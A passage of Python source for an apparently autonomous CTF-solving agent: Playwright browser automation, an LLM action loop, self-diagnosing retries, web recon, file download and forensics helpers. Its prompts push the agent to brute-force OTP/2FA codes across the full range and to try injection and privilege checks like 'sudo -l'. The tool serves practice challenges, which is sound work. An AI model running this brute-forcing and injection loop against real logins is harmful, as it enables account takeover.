                page.wait_for_timeout(1200)
                launch_error = None
                break
            except Exception as e:
                launch_error = e
                log.append(f"Browser launch/connect attempt {launch_attempt + 1}/2 failed: {e}")
                try:
                    if browser:
                        browser.close()
                except Exception:
                    pass
                browser = None
                page = None
                time.sleep(2)

        if launch_error is not None or page is None:
            log.append(
                f"Could not connect to {url} after 2 attempts — the challenge instance may be "
                "offline, restarted, or the port changed. Check picoCTF for a fresh instance URL "
                f"before retrying. Last error: {launch_error}"
            )
            return None, log

        try:
            try:
                html = page.content()
            except Exception:
                html = ""
            comments = re.findall(r"<!--(.*?)-->", html, re.DOTALL)

            try:
                body_text = page.inner_text("body")
            except Exception:
                body_text = ""

            m = FLAG_PATTERN.search(body_text) or FLAG_PATTERN.search(html)
            if m:
                log.append("Flag found immediately on initial page load.")
                browser.close()
                return m.group(0), log
            if network_flag_holder["flag"]:
                log.append("Flag found in a network response body on initial page load (not visible on the page itself).")
                browser.close()
                return network_flag_holder["flag"], log

            lower_text = body_text.lower()
            looks_like_trainer = "learning rate" in lower_text and (
                "run" in lower_text or "train" in lower_text)

            if looks_like_trainer:
                log.append("Detected a click-to-train / tune-a-parameter style challenge — sweeping learning rates.")
                threshold = _extract_target_threshold(body_text)
                log.append(f"Target threshold read from page: {threshold}%")

                for rate in LEARNING_RATE_SWEEP:
                    if time.time() - start > time_budget_seconds:
                        log.append("Time budget reached during sweep.")
                        break
                    if network_flag_holder["flag"]:
                        flag = network_flag_holder["flag"]
                        log.append("Flag found in a network response body during the sweep.")
                        break
                    set_ok = _try_set_learning_rate(page, rate)
                    if not set_ok:
                        log.append("Could not find a rate/parameter input — falling back to general agent.")
                        break
                    clicked = False
                    for t in ["run", "train", "step", "update", "go", "start"]:
                        try:
                            btn = page.get_by_role("button", name=re.compile(t, re.IGNORECASE))
                            if btn.count() > 0:
                                btn.first.click(timeout=1000)
                                clicked = True
                                break
                        except Exception:
                            continue
                    if not clicked:
                        try:
                            buttons = page.locator("button")
                            if buttons.count() > 0:
                                buttons.first.click(timeout=1000)
                                clicked = True
                        except Exception:
                            pass
                    if not clicked:
                        log.append("No run/train button found — falling back to general agent.")
                        break

                    page.wait_for_timeout(500)
                    body_text = page.inner_text("body")
                    m = FLAG_PATTERN.search(body_text)
                    if m:
                        flag = m.group(0)
                        log.append(f"Rate {rate}: flag found.")
                        break
                    acc = _extract_real_accuracy(body_text)
                    log.append(f"Rate {rate}: accuracy = {acc}")
                    if acc is not None and acc >= threshold:
                        for _ in range(16):
                            page.wait_for_timeout(500)
                            if network_flag_holder["flag"]:
                                flag = network_flag_holder["flag"]
                                break
                            body_text = page.inner_text("body")
                            m = FLAG_PATTERN.search(body_text)
                            if m:
                                flag = m.group(0)
                                break
                        if flag:
                            log.append(f"Rate {rate}: threshold reached, flag revealed.")
                            break
                        log.append(
                            f"Rate {rate}: displayed {acc}% (meets the {threshold}% threshold) but no real "
                            "flag appeared — this display might be misleading or need an exact different "
                            "rate. Continuing to try other rates rather than assuming success."
                        )
                        # deliberately no break here — keep sweeping other rates

                if not flag and network_flag_holder["flag"]:
                    flag = network_flag_holder["flag"]
                    log.append("Flag found in a network response body (was delivered via an API call, never shown on the page itself).")

                if flag:
                    page.wait_for_timeout(1000)
                    browser.close()
                    return flag, log
                log.append("Sweep strategy didn't produce a flag — continuing with the general agent.")

            # General agent loop, enriched with comments/hints/console/network
            history = []
            notes = []
            for step in range(max_steps):
                if time.time() - start > time_budget_seconds:
                    log.append(f"Time budget ({time_budget_seconds}s) reached — stopping.")
                    break

                if network_flag_holder["flag"]:
                    flag = network_flag_holder["flag"]
                    log.append(f"Step {step}: flag found in a network response body (never shown on the page itself).")
                    break

                state = _agent_get_page_state(page)
                m = FLAG_PATTERN.search(state["visible_text"])
                if m:
                    flag = m.group(0)
                    log.append(f"Step {step}: flag spotted in page text.")
                    break

                haystack = state["visible_text"] + " " + " ".join(comments) + " " + " ".join(network_log[-20:])
                hinted_paths = sorted(set(re.findall(r"(?<!\w)(/[a-zA-Z][a-zA-Z0-9_\-/]{1,40})", haystack)))[:15]

                # Loop-breaker: if the last several actions were all 'navigate'
                # with no fill/click, OR repeated fills with no click/progress,
                # the agent is stuck — tell it directly.
                recent_actions = [h.get("action", {}).get("action") for h in history[-4:]]
                stuck_nudge = None

                # Hard override: manually guessing OTP/PIN codes one at a time
                # instead of calling brute_force_form. This is a real observed
                # failure mode (especially with faster/cheaper models) — the
                # agent knows the action exists but defaults to the "obvious"
                # one-at-a-time approach anyway, which can never finish a
                # 4+ digit code within any reasonable step budget. Detected
                # directly from the actual field values tried, not just the
                # action type, so it fires reliably regardless of what else
                # the agent interleaves between guesses.
                otp_guess_count = 0
                otp_field_guess = None
                for h in history[-5:]:
                    a = h.get("action", {})
                    if a.get("action") == "fill":
                        val = str(a.get("value", ""))
                        if val.isdigit() and 3 <= len(val) <= 6:
                            otp_guess_count += 1
                            otp_field_guess = a.get("target")
                    elif a.get("action") == "navigate":
                        url_val = str(a.get("url", ""))
                        if re.search(r"(?:otp|code|pin|2fa|token)=\d{3,6}\b", url_val, re.IGNORECASE):
                            otp_guess_count += 1

                if otp_guess_count >= 2:
                    stuck_nudge = (
                        "STOP GUESSING OTP/PIN/2FA CODES ONE AT A TIME. You have manually tried "
                        "multiple individual numeric codes in a row — this wastes turns and CANNOT "
                        "finish within your step budget (a 4-digit code alone has 10,000 possibilities). "
                        "You MUST use the brute_force_form action right now instead: it tries every "
                        "code in ONE action call, done entirely in code (not one LLM turn per guess), "
                        "and stops the instant it finds success. Call it with field_target set to the "
                        "code input" + (f" (you've been filling {otp_field_guess!r})" if otp_field_guess else "")
                        + ", zero_pad matching the code's digit length (e.g. 4 for a 4-digit code), "
                        "start=0, and end=10000 (or 1000 for a 3-digit code, 100000 for 5-digit, etc.)."
                    )
                elif len(recent_actions) >= 3 and all(a == "navigate" for a in recent_actions):
                    stuck_nudge = (
                        "You have done several 'navigate' actions in a row without filling or "
                        "clicking anything — you are wandering. STOP navigating to new URLs. Look "
                        "at input_fields on the current page and take a concrete action: if there's "
                        "a login form and you were given credentials, fill username + password and "
                        "click login RIGHT NOW."
                    )
                elif len(recent_actions) >= 4 and all(a in ("fill", "crack_hash", "run_js") for a in recent_actions):
                    stuck_nudge = (
                        "You are stuck repeating fills / hash-cracking / JS without making progress. "
                        "STOP. If you already clicked login earlier and an OTP/code field is now "
                        "present, login SUCCEEDED — move on to brute_force_form on that field. Do "
                        "NOT keep re-entering passwords or trying to crack the password hash (that "
                        "won't work). Look at current_state.input_fields and take the next real "
                        "step in the plan."
                    )

                msg_obj = {
                    "challenge_description": challenge_description,
                    "current_state": state,
                    "notes_so_far": notes,
                    "html_comments_found": comments[:10],
                    "hinted_paths": hinted_paths,
                    "common_path_recon_sweep": probe_findings,
                    "recent_console_messages": console_log[-10:],
                    "recent_network_requests": network_log[-15:],
                    "recent_history": history[-8:],
                }
                if stuck_nudge:
                    msg_obj["IMPORTANT_NOTICE"] = stuck_nudge
                user_msg = json.dumps(msg_obj, indent=2)[:8000]

                action, raw_reply = _ask_agent_for_action(
                    client, model_id, AGENT_SYSTEM_PROMPT, user_msg, log, f"Step {step}")
                if not action:
                    log.append(f"Step {step}: giving up after retry — stopping.")
                    break

                log.append(f"Step {step}: decided action = {action}")
                if action.get("note"):
                    notes.append(f"[step {step}] {action['note']}")

                if action["action"] == "done":
                    candidate = action.get("flag", "")
                    m2 = FLAG_PATTERN.search(candidate) or FLAG_PATTERN.search(state["visible_text"])
                    if m2:
                        flag = m2.group(0)
                        log.append(f"Step {step}: agent reports done, flag verified against pattern.")
                        break
                    else:
                        log.append(
                            f"Step {step}: agent claimed done with {candidate!r}, but that is not a "
                            "real flag{...} pattern anywhere in the claim or the page — rejecting this "
                            "as a false success and continuing."
                        )
                        history.append({"action": action, "result": "Rejected: not a real flag, keep looking."})
                        page.wait_for_timeout(500)
                        continue
                if action["action"] == "give_up":
                    log.append(f"Step {step}: agent gave up — {action.get('reason', '')}")
                    break

                result = _agent_execute_action(page, action)
                log.append(f"Step {step}: result = {result}")
                if result.startswith(("BRUTE_FORCE_FLAG_FOUND: ", "JS_FLAG_FOUND: ", "SSTI_FLAG_FOUND: ", "FORM_BRUTE_FLAG_FOUND: ", "UPLOAD_FLAG_FOUND: ", "FETCH_FLAG_FOUND: ", "COMMAND_FLAG_FOUND: ")):
                    flag_match = FLAG_PATTERN.search(result)
                    if flag_match:
                        flag = flag_match.group(0)
                        log.append(f"Step {step}: flag recovered from action result.")
                        break
                history.append({"action": action, "result": result})
                page.wait_for_timeout(500)

            if flag:
                page.wait_for_timeout(1000)
        finally:
            browser.close()

    return flag, log


def _diagnose_failed_attempt(client, model_id, challenge_description, attempt_log_text, attempt_number):
    """After a full agent run ends without a flag, ask Claude to actually
    diagnose WHY — what category of technique was tried, what the log
    suggests went wrong, and what fundamentally different approach to try
    next — instead of just re-running the same strategy again (or worse,
    handing the failure back to a human to manually re-brief the agent).
    Returns a short strategic-pivot string to prepend to the next attempt's
    challenge_description, or "" if the diagnosis call itself fails.
    """
    diagnosis_prompt = f"""You are reviewing a failed autonomous CTF-solving attempt so the \
next attempt does better. Here is the original challenge:

{challenge_description}

Here is the full action-by-action log of what the autonomous agent tried on \
attempt {attempt_number} (actions, results, and any errors):

{attempt_log_text[-6000:]}

In 4-6 sentences: (1) name the specific technique/category the agent was \
pursuing, (2) identify the most likely concrete reason it failed (wrong \
endpoint guessed, upload never actually landed, wrong payload syntax, \
looked in the wrong place for the result, hit a login wall, misread a \
response, etc. — be SPECIFIC using the actual log, not generic), and (3) \
give ONE concrete, different next action or technique category to try that \
the log shows was NOT already attempted (e.g. a specific endpoint from the \
recon sweep it never visited, a different injection type, checking sudo -l \
if it got a shell but never checked, re-uploading with a corrected payload, \
etc.). Do not repeat a suggestion the log already shows was tried and \
failed. Be concrete and actionable, not generic advice like "try harder" \
or "explore more"."""

    try:
        response = client.messages.create(
            model=model_id,
            max_tokens=400,
            messages=[{"role": "user", "content": diagnosis_prompt}],
        )
        return "".join(b.text for b in response.content if b.type == "text").strip()
    except Exception:
        return ""


def autonomous_solve_with_retries(url, challenge_description, client, model_id,
                                    max_attempts=3, time_budget_seconds=250, max_steps=50):
    """The actually-autonomous entry point: runs smart_web_solve, and if it
    fails, does NOT stop and hand the failure back to a human to read and
    re-brief. Instead it asks Claude to diagnose the failure from the log
    and propose a genuinely different next approach, folds that diagnosis
    into the challenge description as a strategic pivot, and launches a
    fresh attempt — up to max_attempts times — before finally giving up.

    Returns (flag_or_None, combined_log_lines, attempts_made).
    """
    combined_log = []
    working_description = challenge_description
    tried_summaries = []

    for attempt in range(1, max_attempts + 1):
        combined_log.append(f"\n{'=' * 20} ATTEMPT {attempt}/{max_attempts} {'=' * 20}")
        try:
            flag, attempt_log = smart_web_solve(
                url, working_description, client, model_id,
                time_budget_seconds=time_budget_seconds, max_steps=max_steps,
            )
        except Exception as e:
            attempt_log = [f"Attempt {attempt} crashed: {e}"]
            flag = None

        combined_log.extend(attempt_log)

        if flag:
            combined_log.append(f"\nFlag found on attempt {attempt}/{max_attempts}.")
            return flag, combined_log, attempt

        if attempt == max_attempts:
            combined_log.append(
                f"\nExhausted all {max_attempts} self-retry attempts without a confirmed flag. "
                "Everything each attempt tried is in the log above."
            )
            break

        attempt_log_text = "\n".join(attempt_log)
        combined_log.append(f"\nAttempt {attempt} failed — asking Claude to diagnose and pivot strategy…")
        diagnosis = _diagnose_failed_attempt(client, model_id, challenge_description, attempt_log_text, attempt)
        if diagnosis:
            combined_log.append(f"Diagnosis for next attempt:\n{diagnosis}")
            tried_summaries.append(f"Attempt {attempt} tried an approach that failed. Diagnosis: {diagnosis}")
        else:
            combined_log.append("Diagnosis call failed — retrying with the original description unchanged.")

        if tried_summaries:
            working_description = (
                challenge_description
                + "\n\n--- Notes from previous failed attempts (do not repeat these mistakes) ---\n"
                + "\n".join(tried_summaries)
            )

    return None, combined_log, max_attempts


def load_config():
    if CONFIG_PATH.exists():
        try:
            return json.loads(CONFIG_PATH.read_text())
        except Exception:
            return {}
    return {}


def save_config(cfg):
    CONFIG_PATH.write_text(json.dumps(cfg, indent=2))


def ensure_excel():
    if not EXCEL_PATH.exists():
        wb = Workbook()
        ws = wb.active
        ws.title = "Answers"
        ws.append(["Timestamp", "Category", "Question", "Attached File", "Answer", "Full Analysis"])
        for col, width in zip("ABCDEF", [19, 14, 40, 20, 30, 60]):
            ws.column_dimensions[col].width = width
        wb.save(EXCEL_PATH)


def append_to_excel(category, question, filename, answer, full_text):
    ensure_excel()
    wb = load_workbook(EXCEL_PATH)
    ws = wb["Answers"]
    ws.append([
        datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        category,
        question[:500],
        filename or "",
        answer,
        full_text,
    ])
    wb.save(EXCEL_PATH)


def extract_answer_line(text):
    for line in text.splitlines():
        if line.strip().upper().startswith("ANSWER:"):
            return line.split(":", 1)[1].strip()
    return "(see full analysis)"


def fetch_web_recon(url):
    """Fetch page source, headers, cookies, robots.txt, and HTML comments
    from a challenge URL — the automatic equivalent of 'view source' /
    'check dev console' / 'check robots.txt' that CyLab web questions ask for.
    Returns (summary_text, error_or_None).
    """
    if requests is None:
        return None, "The 'requests' library isn't installed. Run: pip install requests"

    if not url:
        return None, None
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    parts = []
    try:
        resp = requests.get(url, timeout=8, headers={"User-Agent": "Mozilla/5.0 (CTF-assistant)"})
        parts.append(f"URL: {url}")
        parts.append(f"Status: {resp.status_code}")
        parts.append("Headers:\n" + "\n".join(f"  {k}: {v}" for k, v in resp.headers.items()))
        if resp.cookies:
            parts.append("Cookies:\n" + "\n".join(f"  {c.name} = {c.value}" for c in resp.cookies))
        html = resp.text[:15000]
        parts.append("Page source (truncated):\n" + html)
        comments = re.findall(r"<!--(.*?)-->", resp.text, re.DOTALL)
        if comments:
            parts.append("HTML comments found:\n" + "\n".join(f"  <!--{c.strip()}-->" for c in comments[:20]))
    except Exception as e:
        return None, f"Could not fetch {url}: {e}"

    try:
        robots_url = url.rstrip("/") + "/robots.txt"
        r = requests.get(robots_url, timeout=6)
        if r.status_code == 200 and r.text.strip():
            parts.append(f"robots.txt ({robots_url}):\n{r.text[:3000]}")
    except Exception:
        pass  # robots.txt is best-effort, not fatal

    return "\n\n".join(parts), None


def download_file_from_url(url, max_bytes=50 * 1024 * 1024, timeout=20):
    """Download a challenge file directly from a URL and save it locally —
    the automated equivalent of the person clicking the challenge's download
    link and saving it to disk. The resulting local path can then be pushed
    into self.attached_paths exactly like a manually-browsed file, so it
    flows through the same forensics / RSA-decrypt / Analyze / Smart
    Auto-Solve pipeline without any special-casing.

    Streams to disk with a hard size cap (default 50MB) so a mistaken link
    (e.g. to a big unrelated file) can't hang the app or fill the disk.
    Returns (local_path, error_or_None).
    """
    if requests is None:
        return None, "The 'requests' library isn't installed. Run: pip install requests"
    if not url:
        return None, "No URL given."
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    try:
        DOWNLOAD_DIR.mkdir(exist_ok=True)
        resp = requests.get(
            url, stream=True, timeout=timeout,
            headers={"User-Agent": "Mozilla/5.0 (CTF-assistant)"},
        )
        resp.raise_for_status()

        # Prefer the filename the server tells us (Content-Disposition),
        # falling back to the last path segment of the URL.
        filename = None
        cd = resp.headers.get("content-disposition", "")
        m = re.search(r'filename\*?=(?:UTF-8\'\')?"?([^";]+)"?', cd)
        if m:
            filename = os.path.basename(m.group(1).strip())
        if not filename:
            filename = os.path.basename(url.split("?")[0].rstrip("/")) or "downloaded_file"
        filename = re.sub(r'[\\/*?:"<>|]', "_", filename)  # strip characters unsafe for filenames

        base, ext = os.path.splitext(filename)
        dest = DOWNLOAD_DIR / filename
        i = 1
        while dest.exists():
            dest = DOWNLOAD_DIR / f"{base}_{i}{ext}"
            i += 1

        total = 0
        try:
            with open(dest, "wb") as f:
                for chunk in resp.iter_content(chunk_size=65536):
                    if not chunk:
                        continue
                    total += len(chunk)
                    if total > max_bytes:
                        f.close()
                        try:
                            dest.unlink()
                        except Exception:
                            pass
                        return None, (
                            f"File exceeds the {max_bytes // (1024 * 1024)}MB safety limit — "
                            "stopped downloading. If this is really the challenge file, download it "
                            "manually and use 'Attach file(s)…' instead."
                        )
                    f.write(chunk)
        except Exception as e:
            try:
                dest.unlink(missing_ok=True)
            except Exception:
                pass
            return None, f"Download interrupted: {e}"

        if total == 0:
            try:
                dest.unlink()
            except Exception:
                pass
            return None, "The URL returned an empty response — nothing was downloaded."

        return str(dest), None
    except Exception as e:
        return None, f"Could not download {url}: {e}"


FILE_URL_EXTENSIONS = {
    ".zip", ".tar", ".gz", ".tgz", ".7z", ".rar", ".xz",
    ".png", ".jpg", ".jpeg", ".gif", ".bmp", ".webp", ".ico", ".svg",
    ".pdf", ".txt", ".csv", ".json", ".xml", ".log",
    ".pcap", ".pcapng", ".cap",
    ".db", ".sqlite", ".sqlite3",
    ".enc", ".bin", ".dat", ".raw", ".img",
    ".exe", ".dll", ".so", ".dylib", ".elf", ".o", ".out",
    ".py", ".c", ".cpp", ".h", ".java", ".class", ".jar",
    ".apk", ".ipa",
    ".pem", ".key", ".crt", ".p12", ".pfx",
    ".wav", ".mp3", ".mp4", ".mov",
    ".docx", ".xlsx", ".pptx", ".doc", ".xls",
}


def detect_url_kind(url, timeout=8):
    """Figure out whether a link the user pasted is (a) a challenge webpage
    meant to be operated (logged into, clicked around, exploited) or (b) a
    downloadable file meant to be fetched and analyzed locally (a binary,
    image, archive, pcap, database, etc.) — so the app can route it to the
    right pipeline without the user having to pick a mode.

    Returns (kind, reason) where kind is "file" or "webpage".
    """
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    # Fast path: an unambiguous file extension in the path settles it
    # without even needing a network round-trip.
    path_part = url.split("?")[0].split("#")[0].rstrip("/")
    ext = os.path.splitext(path_part)[1].lower()
    if ext in FILE_URL_EXTENSIONS:
        return "file", f"URL path ends in {ext!r} — treating this as a file to download."

    if requests is None:
        return "webpage", "The 'requests' library isn't installed — defaulting to webpage mode."

    try:
        resp = requests.head(url, timeout=timeout, allow_redirects=True,
                              headers={"User-Agent": "Mozilla/5.0 (CTF-assistant)"})
        cd = resp.headers.get("content-disposition", "")
        ct = resp.headers.get("content-type", "").lower()
        if "attachment" in cd.lower():
            return "file", f"Content-Disposition header says 'attachment' — this is a file download."
        if ct and not ct.startswith("text/html") and "application/json" not in ct:
            return "file", f"Content-Type is {ct!r} (not a webpage) — treating this as a file to download."
        return "webpage", f"Content-Type is {ct or 'text/html'} — treating this as a webpage to interact with."
    except Exception as e:
        # Some servers reject HEAD requests (405) — fall back to a tiny
        # ranged GET before giving up and defaulting to webpage mode.
        try:
            resp = requests.get(url, timeout=timeout, stream=True,
                                 headers={"User-Agent": "Mozilla/5.0 (CTF-assistant)", "Range": "bytes=0-0"})
            ct = resp.headers.get("content-type", "").lower()
            cd = resp.headers.get("content-disposition", "")
            resp.close()
            if "attachment" in cd.lower():
                return "file", f"Content-Disposition header says 'attachment' — this is a file download."
            if ct and not ct.startswith("text/html") and "application/json" not in ct:
                return "file", f"Content-Type is {ct!r} (not a webpage) — treating this as a file to download."
            return "webpage", f"Content-Type is {ct or 'text/html'} — treating this as a webpage to interact with."
        except Exception as e2:
            return "webpage", f"Could not probe the URL ({e2}) — defaulting to webpage mode."


def _extract_real_accuracy(text):
    """Find a percentage in the page that looks like an actual RESULT, not a
    static label like 'Target accuracy: 75%'. Ignores any % whose nearby
    preceding text contains 'target'/'goal' and returns the last remaining
    match, since results typically render after labels/goals in page order.
    """
    candidates = []
    for m in re.finditer(r"(\d{1,3}(?:\.\d+)?)\s?%", text):
        start = max(0, m.start() - 25)
        context = text[start:m.start()].lower()
        if "target" in context or "goal" in context:
            continue
        candidates.append(float(m.group(1)))
    return candidates[-1] if candidates else None


# Generic flag pattern — matches academy{...}, flag{...}, picoCTF{...}, or
# any other platform's word{...} format, since embedded/nested challenges
# (like this one) can use a different convention than the outer platform.
#
# The naive version of this (any word{...}) produces false positives when
# scanning things like minified JS bundles, which are full of code shaped
# exactly like that — e.g. `return{end:b[c]}`. Two filters knock those out:
# reject common code keywords as the prefix, and reject content containing
# code-typical punctuation (colons, brackets, parens, quotes, equals) that
# real flags essentially never contain.
_FLAG_CODE_KEYWORD_STOPLIST = {
    "return", "function", "if", "else", "for", "while", "var", "let", "const",
    "new", "typeof", "catch", "switch", "case", "default", "class", "import",
    "export", "async", "await", "yield", "throw", "try", "finally", "do",
    "instanceof", "void", "delete", "extends", "static", "get", "set", "in",
    "of", "this", "super", "break", "continue", "with",
}
_RAW_FLAG_PATTERN = re.compile(r"([A-Za-z][A-Za-z0-9_]{2,20})\{([^{}]{3,150})\}")


class _FlagPatternMatcher:
    def search(self, text):
        for m in _RAW_FLAG_PATTERN.finditer(text):
            prefix, content = m.group(1), m.group(2)
            if prefix.lower() in _FLAG_CODE_KEYWORD_STOPLIST:
                continue
            if re.search(r"""[:;()\[\]="']""", content):
                continue
            return m
        return None


FLAG_PATTERN = _FlagPatternMatcher()

LEARNING_RATE_SWEEP = [0.005, 0.01, 0.02, 0.05, 0.08, 0.1, 0.15, 0.2, 0.3,
                       0.4, 0.5, 0.7, 1.0, 1.5, 2.0, 3.0, 5.0]


def _try_set_learning_rate(page, value):
    """Best-effort: find whatever input controls the learning rate and set
    it. Tries a labeled field first, then falls back to any number input,
    then any input on the page at all.
    """
    for strategy in (
        lambda: page.get_by_label(re.compile("learning rate", re.IGNORECASE)),
        lambda: page.locator("input[type='number']"),
        lambda: page.locator("input[type='range']"),
        lambda: page.locator("input"),
    ):
        try:
            inp = strategy()
            if inp.count() > 0:
                inp.first.fill(str(value))
                return True
        except Exception:
            continue
    return False


def auto_solve_challenge(url, accuracy_threshold=75, time_budget_seconds=150, click_wait_ms=500):
    """Open the challenge in a real (visible) browser and sweep through a set
    of learning-rate values (this class of challenge is explicitly about
    tuning that parameter — repeatedly clicking 'Run' with the same default
    rate just reproduces the same result). Stops as soon as a flag appears,
    a genuine accuracy result crosses the threshold, or the time budget is
    used up — kept well under a typical 3-minute challenge timer.

    Returns (flag_or_None, last_page_text, log_lines).
    """
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    log = []
    flag = None
    last_text = ""
    flag_pattern = FLAG_PATTERN
    run_button_texts = ["run", "train", "step", "update", "go", "start"]
    start_time = time.time()

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=False)
        try:
            page = browser.new_page()
            page.goto(url, timeout=20000)
            page.wait_for_timeout(1000)

            for rate in LEARNING_RATE_SWEEP:
                if time.time() - start_time > time_budget_seconds:
                    log.append(f"Time budget ({time_budget_seconds}s) reached — stopping sweep.")
                    break

                set_ok = _try_set_learning_rate(page, rate)
                log.append(f"Learning rate {rate}: input set = {set_ok}")
                if not set_ok:
                    log.append("Could not find a learning-rate input — stopping (try manually).")
                    break

                clicked = False
                for t in run_button_texts:
                    try:
                        btn = page.get_by_role("button", name=re.compile(t, re.IGNORECASE))
                        if btn.count() > 0:
                            btn.first.click(timeout=1000)
                            clicked = True
                            break
                    except Exception:
                        continue
                if not clicked:
                    try:
                        buttons = page.locator("button")
                        if buttons.count() > 0:
                            buttons.first.click(timeout=1000)
                            clicked = True
                    except Exception:
                        pass
                if not clicked:
                    log.append("No run button found — stopping.")
                    break

                page.wait_for_timeout(click_wait_ms)
                body_text = page.inner_text("body")
                last_text = body_text

                m = flag_pattern.search(body_text)
                if m:
                    flag = m.group(0)
                    log.append(f"Learning rate {rate}: flag found!")
                    break

                acc = _extract_real_accuracy(body_text)
                log.append(f"Learning rate {rate}: accuracy = {acc}")

                if acc is not None and acc >= accuracy_threshold:
                    log.append(f"Learning rate {rate}: threshold hit — waiting for flag to render…")
                    # Poll for up to ~8s instead of one short fixed wait, in
                    # case the page reveals the flag with a delay/animation.
                    for _ in range(16):
                        page.wait_for_timeout(500)
                        body_text = page.inner_text("body")
                        last_text = body_text
                        m = flag_pattern.search(body_text)
                        if m:
                            flag = m.group(0)
                            log.append(f"Learning rate {rate}: flag revealed after delay.")
                            break
                    if not flag:
                        log.append(f"Learning rate {rate}: threshold hit but no flag appeared within 8s.")
                    break

            if flag:
                page.wait_for_timeout(1200)  # leave it open so the user can see the flag too
        finally:
            browser.close()

    return flag, last_text, log


def read_sqlite_db(path, max_rows_per_table=200):
    """Dump every table's schema and rows from a SQLite database as readable
    text — for challenges that leak a .db file (user tables, password hashes,
    hidden flag columns, etc.). Returns a text summary, or None if the file
    isn't a readable SQLite database.
    """
    import sqlite3
    try:
        conn = sqlite3.connect(path)
        conn.text_factory = lambda b: b.decode("utf-8", errors="replace")
        cur = conn.cursor()
        cur.execute("SELECT name FROM sqlite_master WHERE type='table';")
        tables = [r[0] for r in cur.fetchall()]
    except Exception:
        return None

    if not tables:
        conn.close()
        return None

    sections = []
    for table in tables:
        try:
            cur.execute(f"PRAGMA table_info('{table}');")
            cols = [r[1] for r in cur.fetchall()]
            cur.execute(f"SELECT * FROM '{table}' LIMIT {max_rows_per_table};")
            rows = cur.fetchall()
            lines = [f"Table '{table}' — columns: {', '.join(cols)}", f"({len(rows)} row(s) shown):"]
            for row in rows:
                lines.append("  " + " | ".join(str(v) for v in row))
            sections.append("\n".join(lines))
        except Exception as e:
            sections.append(f"Table '{table}': could not read — {e}")

    conn.close()
    return "\n\n".join(sections)


def hex_dump_preview(path, num_bytes=128):
    """Always-available fallback (no external tools needed): dump the first
    N bytes as hex + ASCII, like `xxd`. Crucial for crypto challenges since
    header/magic bytes (e.g. OpenSSL's 'Salted__') identify the format.
    """
    try:
        with open(path, "rb") as f:
            data = f.read(num_bytes)
        lines = []
        for i in range(0, len(data), 16):
            chunk = data[i:i + 16]
            hex_part = " ".join(f"{b:02x}" for b in chunk)
            ascii_part = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
            lines.append(f"{i:08x}  {hex_part:<48}  {ascii_part}")
        return "\n".join(lines)
    except Exception:
        return None


_BINARY_MAGIC = {
    b"\x7fELF": "ELF (Linux/Unix executable or shared object)",
    b"MZ": "PE (Windows executable/DLL)",
    b"\xcf\xfa\xed\xfe": "Mach-O 64-bit (macOS executable)",
    b"\xce\xfa\xed\xfe": "Mach-O 32-bit (macOS executable)",
    b"\xca\xfe\xba\xbe": "Mach-O universal/fat binary (macOS)",
}


def _detect_binary_format(path):
    try:
        with open(path, "rb") as f:
            header = f.read(8)
    except Exception:
        return None
    for magic, label in _BINARY_MAGIC.items():
        if header.startswith(magic):
            return label
    return None


def run_binary_forensics(path):
    """For an attached ELF/PE/Mach-O executable: run `file`, `nm` (symbols),
    and a disassembly excerpt via `objdump` (Linux-style binaries) or
    `otool` (Mach-O, native on macOS) — plus quick best-effort security
    mitigation flags (PIE/NX/stack canary). This is the reverse-engineering
    equivalent of run_file_forensics(): gives Claude what a person would see
    poking at the binary in a terminal, without needing to actually execute it.
    Returns a text block, or None if the tools aren't available / it's not
    a recognizable binary.
    """
    fmt = _detect_binary_format(path)
    if not fmt:
        return None

    sections = [f"Detected binary format: {fmt}"]

    if shutil.which("file"):
        try:
            out = subprocess.run(["file", path], capture_output=True, text=True, timeout=10)
            if out.stdout.strip():
                sections.append("`file` output:\n" + out.stdout.strip())
        except Exception:
            pass

    # Symbol table — reveals function names (often self-documenting for CTFs,
    # e.g. "check_flag", "win", "backdoor").
    if shutil.which("nm"):
        try:
            out = subprocess.run(["nm", "-a", path], capture_output=True, text=True, timeout=15)
            symbols = out.stdout.strip() or out.stderr.strip()
            if symbols:
                sections.append("Symbol table (`nm`), truncated:\n" + symbols[:3000])
        except Exception:
            pass

    # Disassembly excerpt. objdump for ELF/PE (works cross-platform if
    # binutils is installed); otool for Mach-O (ships with Xcode CLT on Mac).
    if "Mach-O" in fmt and shutil.which("otool"):
        try:
            out = subprocess.run(["otool", "-tV", path], capture_output=True, text=True, timeout=20)
            if out.stdout.strip():
                sections.append("Disassembly excerpt (`otool -tV`, truncated):\n" + out.stdout[:4000])
        except Exception:
            pass
        try:
            hdr = subprocess.run(["otool", "-hv", path], capture_output=True, text=True, timeout=10)
            if hdr.stdout.strip():
                sections.append("Mach-O header flags (`otool -hv`) — look for PIE/NX-relevant flags:\n" + hdr.stdout.strip())
        except Exception:
            pass
    elif shutil.which("objdump"):
        try:
            out = subprocess.run(
                ["objdump", "-d", "-M", "intel", "--no-show-raw-insn", path],
                capture_output=True, text=True, timeout=20,
            )
            if out.stdout.strip():
                sections.append("Disassembly excerpt (`objdump -d`, truncated):\n" + out.stdout[:5000])
        except Exception:
            try:
                out = subprocess.run(["objdump", "-d", path], capture_output=True, text=True, timeout=20)
                if out.stdout.strip():
                    sections.append("Disassembly excerpt (`objdump -d`, truncated):\n" + out.stdout[:5000])
            except Exception:
                pass
        try:
            hdr = subprocess.run(["objdump", "-f", path], capture_output=True, text=True, timeout=10)
            if hdr.stdout.strip():
                sections.append("File headers (`objdump -f`):\n" + hdr.stdout.strip())
        except Exception:
            pass

    if not (shutil.which("otool") or shutil.which("objdump")):
        sections.append(
            "(No disassembler found — install Xcode Command Line Tools for `otool` "
            "(`xcode-select --install`), or `brew install binutils` for `objdump`, "
            "to get a disassembly excerpt.)"
        )

    return "\n\n".join(sections)


def run_file_forensics(path):
    """Run exiftool / strings / binwalk on an attached file (whichever are
    installed on the user's machine), plus an always-available hex dump of
    the header, and — if it looks like an executable — a reverse-engineering
    pass (file/nm/objdump or otool). Never raises — missing tools are just
    skipped.
    """
    sections = []

    # If it's a SQLite database (e.g. a leaked users.db), dump the actual
    # tables/rows — that's the real content, far more useful than a hex dump.
    db_dump = read_sqlite_db(path)
    if db_dump:
        sections.append(f"SQLite database contents:\n{db_dump[:6000]}")
